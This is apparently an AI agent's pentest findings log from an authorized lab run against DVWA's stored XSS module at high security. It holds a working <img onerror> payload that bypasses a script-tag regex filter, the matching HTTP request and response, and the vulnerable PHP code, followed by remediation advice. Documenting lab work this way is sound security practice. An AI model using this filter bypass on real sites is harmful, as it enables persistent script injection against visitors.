# Findings Log — DVWA Stored Cross Site Scripting (XSS), Security: High

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/xss_s/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Stored Cross Site Scripting (XSS)
- DVWA page id: xss_s
- Security level: high
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — MCP/Burp pre-flight validated for the XSS engagement
- Phase: scope-and-authorization / recon
- Status: confirmed
- Severity: info
- Target/endpoint: Kali MCP server, Burp MCP, Burp proxy listener, DVWA base URL
- Timestamp: 2026-08-18T09:29:31Z
- Description: Pre-flight completed before touching the DVWA XSS modules. Kali API server is reachable and healthy, although it reports all_essential_tools_available=false with dirb/gobuster/nikto/nmap unavailable. Burp MCP is reachable, a fresh canary sent from Kali through the Burp proxy landed in Burp proxy history, and DVWA responded through the proxy at the expected base URL.
- Evidence:
  - Command: mcp__kali__server_health
  - Output: status=healthy; message="Kali Linux Tools API Server is running"; all_essential_tools_available=false; tools_status dirb=false gobuster=false nikto=false nmap=false
  - Command: mcp__burp__get_proxy_http_history(count=1, offset=0)
  - Output: successful response from proxy history API (Burp MCP reachable)
  - Command: mcp__kali__execute_command: curl -m 12 -s -x http://[REDACTED_INTERNAL_IP]:8080 -o /dev/null -w '%{http_code}' http://example.com/diag-canary-20260818-xss
  - Output: 404
  - Command: mcp__burp__get_proxy_http_history_regex(count=5, offset=0, regex=diag-canary-20260818-xss)
  - Output: request GET /diag-canary-20260818-xss HTTP/1.1 present in Burp history with HTTP/1.1 404 Not Found response
  - Command: mcp__kali__execute_command: curl -m 12 -s -x http://[REDACTED_INTERNAL_IP]:8080 -i http://[REDACTED_INTERNAL_IP]/dvwa/login.php | head -40
  - Output: HTTP/1.1 200 OK from Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12; title Login :: Damn Vulnerable Web Application (DVWA)
- Impact: establishes auditable proxy coverage and confirms the target is reachable in the expected state before testing.
- Remediation: n/a

## F-002 — Stored XSS bypasses regex-based `<script>` filtering in guestbook `txtName`
- Phase: vuln-analysis / exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/xss_s/
- Timestamp: 2026-08-18T09:29:31Z
- Description: At security level HIGH the application uses a regex to strip script tags from the name field, but still stores and later renders other executable HTML. The exact `<img ... onerror=...>` payload executed on render and produced the `SXSS` marker.
- Evidence:
  - Command: proxied DVWA request/response recorded in [evidence/http-proof.txt](evidence/http-proof.txt)
  - Output: Browser evidence: `document.querySelector("#xssproof").textContent` returned `SXSS` after rendering.
  - Screenshots:

    ![F-002 payload state](evidence/2026-08-18_F-002_payload_form.png)

    ![F-002 result state](evidence/2026-08-18_F-002_result.png)
- Reproduction (step-by-step):
  1. Log in to DVWA as `admin/password`.
  2. Set the security level to `high`.
  3. Open Stored Cross Site Scripting (XSS).
  4. Use the exact payload/input below.
  5. Submit the request or load the exact browser URL.
  6. Observe the proving behavior described below.
- Exact successful payload/input:

  ```text
  <img src=x onerror="document.body.insertAdjacentHTML('beforeend','<div id=xssproof>SXSS</div>')">
  ```

HTTP Request
```http
POST /dvwa/vulnerabilities/xss_s/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Content-Type: application/x-www-form-urlencoded
Cookie: [authenticated DVWA session; security=high]

txtName=<img src=x onerror="document.body.insertAdjacentHTML('beforeend','<div id=xssproof>SXSS</div>')">&mtxMessage=stored check&btnSign=Sign Guestbook
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...

<div id="guestbook_comments">Name: <img src=x onerror="document.body.insertAdjacentHTML('beforeend','<div id=xssproof>SXSS</div>')"><br />Message: stored check<br /></div>
```

- Why this evidence proves the finding: Browser evidence: `document.querySelector("#xssproof").textContent` returned `SXSS` after rendering.
- Vulnerable code:

```php
$message = strip_tags( addslashes( $message ) );
$message = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $message );
$message = htmlspecialchars( $message );
$name = preg_replace( '/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', '', $name );
$name = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $name );
...
$guestbook .= "<div id=\"guestbook_comments\">Name: {$name}<br />" . "Message: {$comment}<br /></div>\n";
```
- Why it is vulnerable: The regex targets only script tags; it does not encode or safely render the stored value. Event handlers on other elements still execute when the guestbook entry is displayed.
- File/path reference:
  `D:\xampp\htdocs\dvwa\vulnerabilities\xss_s\source\high.php`; `D:\xampp\htdocs\dvwa\dvwa\includes\dvwaPage.inc.php` (guestbook renderer)
- Impact: Persistent script execution against future visitors, including administrators, with the ability to alter page content and execute arbitrary JavaScript in the application origin.
- Remediation: Perform context-appropriate output encoding on every untrusted value before it reaches the browser; avoid blacklist-based filtering; validate inputs only as a secondary control; and keep dangerous inline script/event-handler sinks out of templates.
